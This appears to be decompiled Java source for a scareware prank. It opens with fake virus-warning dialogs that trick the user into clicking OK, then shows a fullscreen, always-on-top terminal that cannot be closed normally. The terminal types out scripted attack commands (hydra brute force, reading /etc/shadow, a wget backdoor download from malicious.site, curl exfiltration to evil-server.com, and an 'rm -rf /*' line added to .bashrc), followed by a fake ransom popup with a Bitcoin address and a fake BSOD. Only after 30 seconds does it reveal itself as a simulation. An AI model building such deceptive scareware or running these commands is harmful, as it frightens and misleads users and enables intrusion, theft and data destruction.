import Terminal.1;
import Terminal.2;
import Terminal.3;
import Terminal.4;
import java.awt.BorderLayout;
import java.awt.Color;
import java.awt.Component;
import java.awt.Font;
import java.awt.GraphicsDevice;
import java.awt.GraphicsEnvironment;
import java.awt.Toolkit;
import javax.swing.JButton;
import javax.swing.JDialog;
import javax.swing.JFrame;
import javax.swing.JLabel;
import javax.swing.JOptionPane;
import javax.swing.JPanel;
import javax.swing.JTextArea;
import javax.swing.SwingUtilities;
import javax.swing.Timer;

public class Terminal extends JFrame {
   private JTextArea terminal;
   private Timer typeTimer;
   private String[] hackScript = new String[]{"> whoami", "root@haxor-pc:~#", "> sudo su -", "Password: ********", "root@haxor-pc:~#", "> nmap -sS -p 1-65535 192.168.1.1", "PORT     STATE    SERVICE", "22/tcp   open     ssh", "80/tcp   open     http", "443/tcp  open     https", "3389/tcp open     rdp", "root@haxor-pc:~#", "> hydra -l admin -p password.txt ssh://192.168.1.1", "[ATTEMPT] target: 192.168.1.1 login: admin password: 123456", "[ATTEMPT] target: 192.168.1.1 login: admin password: password", "[ATTEMPT] target: 192.168.1.1 login: admin password: admin", "[SUCCESS] target: 192.168.1.1 login: admin password: admin123", "root@haxor-pc:~#", "> ssh admin@192.168.1.1", "Welcome to Ubuntu 20.04.3 LTS", "admin@server:~$", "> cat /etc/passwd", "root:x:0:0:root:/root:/bin/bash", "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin", "bin:x:2:2:bin:/bin:/usr/sbin/nologin", "admin:x:1000:1000:admin:/home/admin:/bin/bash", "admin@server:~$", "> wget http://malicious.site/backdoor.sh", "backdoor.sh downloaded", "admin@server:~$", "> chmod +x backdoor.sh", "admin@server:~$", "> ./backdoor.sh &", "[+] Backdoor installed on port 31337", "admin@server:~$", "> exit", "root@haxor-pc:~#", "> echo 'YOU HAVE BEEN HACKED' | wall", "Broadcast message from root@haxor-pc (pts/0) (Sat Dec 21 14:30:00 2024):", "YOU HAVE BEEN HACKED", "root@haxor-pc:~#", "> cat /proc/cpuinfo > stolen_data.txt", "> cat /etc/shadow >> stolen_data.txt", "> ls -la /home/* >> stolen_data.txt", "root@haxor-pc:~#", "> tar -czf stolen_data.tar.gz stolen_data.txt", "root@haxor-pc:~#", "> curl -X POST -F 'file=@stolen_data.tar.gz' http://evil-server.com/upload", "[+] Data exfiltrated successfully", "root@haxor-pc:~#", "> rm -rf stolen_data.txt stolen_data.tar.gz", "root@haxor-pc:~#", "> history -c", "root@haxor-pc:~#", "> echo 'rm -rf /* --no-preserve-root' >> .bashrc", "root@haxor-pc:~#", "> shutdown -r now", "System will reboot in 60 seconds...", "Broadcast message from root (tty1) (Sat Dec 21 14:31:00 2024):", "THE SYSTEM IS GOING DOWN FOR REBOOT!"};
   private int currentLine = 0;
   private int charIndex = 0;
   private String currentOutput = "";

   public Terminal() {
      this.setTitle("Terminal - You've been hacked!");
      this.setSize(900, 600);
      this.setDefaultCloseOperation(0);
      this.setLocationRelativeTo((Component)null);
      this.terminal = new JTextArea();
      this.terminal.setBackground(Color.BLACK);
      this.terminal.setForeground(Color.GREEN);
      this.terminal.setFont(new Font("Monospaced", 1, 14));
      this.terminal.setEditable(false);
      this.terminal.setCaretColor(Color.GREEN);
      this.setUndecorated(true);
      GraphicsEnvironment ge = GraphicsEnvironment.getLocalGraphicsEnvironment();
      GraphicsDevice[] gs = ge.getScreenDevices();
      if (gs.length > 1) {
         this.setExtendedState(6);
      }

      Timer cursorTimer = new Timer(500, (e) -> {
         String text = this.terminal.getText();
         if (text.endsWith("█")) {
            this.terminal.setText(text.substring(0, text.length() - 1));
         } else {
            this.terminal.append("█");
         }

      });
      cursorTimer.start();
      this.add(this.terminal);
      this.addWindowListener(new 1(this));
      this.setAlwaysOnTop(true);
      this.typeTimer = new Timer(50, new 2(this));
      this.addKeyListener(new 3(this));
      this.setFocusable(true);
      this.requestFocus();
   }

   private void addScaryPopup() {
      for(int i = 0; i < 5; ++i) {
         SwingUtilities.invokeLater(() -> {
            JDialog popup = new JDialog();
            popup.setUndecorated(true);
            popup.setSize(400, 200);
            popup.setLocation((int)(Math.random() * (double)(Toolkit.getDefaultToolkit().getScreenSize().width - 400)), (int)(Math.random() * (double)(Toolkit.getDefaultToolkit().getScreenSize().height - 200)));
            JLabel message = new JLabel("<html><center><font color='red' size='6'>YOUR FILES ARE ENCRYPTED!</font><br>Send 0.5 BTC to: bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh<br>Or lose everything forever!</center></html>", 0);
            popup.add(message);
            popup.setVisible(true);
            Timer jiggleTimer = new Timer(100, new 4(this, popup));
            jiggleTimer.start();
         });
      }

      Toolkit.getDefaultToolkit().beep();
      Timer exitTimer = new Timer(30000, (e) -> {
         JOptionPane.showMessageDialog(this, "<html><center><h1>THIS WAS A SIMULATION</h1><h3>Educational Purpose Only</h3><p>No actual hacking occurred.<br>Your computer is safe.<br>This was 100% harmless.</p><p><small>Cybersecurity Awareness Demo</small></p></center></html>", "SAFE - Educational Tool", 2);
         JButton exitBtn = new JButton("Click here to exit simulation");
         exitBtn.setBackground(Color.RED);
         exitBtn.setForeground(Color.WHITE);
         exitBtn.setFont(new Font("Arial", 1, 20));
         exitBtn.addActionListener((ev) -> {
            System.exit(0);
         });
         JPanel panel = new JPanel(new BorderLayout());
         panel.add(exitBtn, "Center");
         panel.setBackground(Color.BLACK);
         JDialog exitDialog = new JDialog();
         exitDialog.setUndecorated(true);
         exitDialog.setSize(600, 100);
         exitDialog.setLocationRelativeTo((Component)null);
         exitDialog.add(panel);
         exitDialog.setVisible(true);
      });
      exitTimer.setRepeats(false);
      exitTimer.start();
   }

   private void showFakeAccessDenied() {
      JDialog bsod = new JDialog();
      bsod.setUndecorated(true);
      bsod.setSize(this.getWidth(), this.getHeight());
      bsod.setLocation(this.getX(), this.getY());
      JTextArea bsodText = new JTextArea();
      bsodText.setBackground(Color.BLUE);
      bsodText.setForeground(Color.WHITE);
      bsodText.setFont(new Font("Lucida Console", 0, 16));
      bsodText.setText("A problem has been detected and Windows has been shut down to prevent damage\nto your computer.\n\nSYSTEM_THREAD_EXCEPTION_NOT_HANDLED\n\nIf this is the first time you've seen this error screen,\nrestart your computer. If this screen appears again, follow\nthese steps:\n\nCheck to make sure any new hardware or software is properly installed.\nIf this is a new installation, ask your hardware or software manufacturer\nfor any Windows updates you might need.\n\nTechnical information:\n\n*** STOP: 0x00000050 (0xFD3094C2,0x00000001,0xFBFE7617,0x00000000)\n\n***  haxor.sys - Address FBFE7617 base at FBFE5000, DateStamp 3ddabf17");
      bsodText.setEditable(false);
      bsod.add(bsodText);
      bsod.setVisible(true);
   }

   public void startSimulation() {
      this.typeTimer.start();
   }

   public static void main(String[] args) {
      for(int warnings = 0; warnings < 2; ++warnings) {
         String[] messages = new String[]{"⚠️  WARNING: Viruses have been detected on your computer.\n Please Click OK to Remove Them", "⚠️  Are you sure you want to continue? Click OK to continue..."};
         int response = JOptionPane.showConfirmDialog((Component)null, messages[warnings], "⚠️ Virus Detected ⚠️" + (warnings + 1) + "/2", 2, 2);
         if (response != 0) {
            System.exit(0);
         }
      }

      SwingUtilities.invokeLater(() -> {
         Terminal simulator = new Terminal();
         simulator.setVisible(true);
         simulator.startSimulation();
      });
   }
}
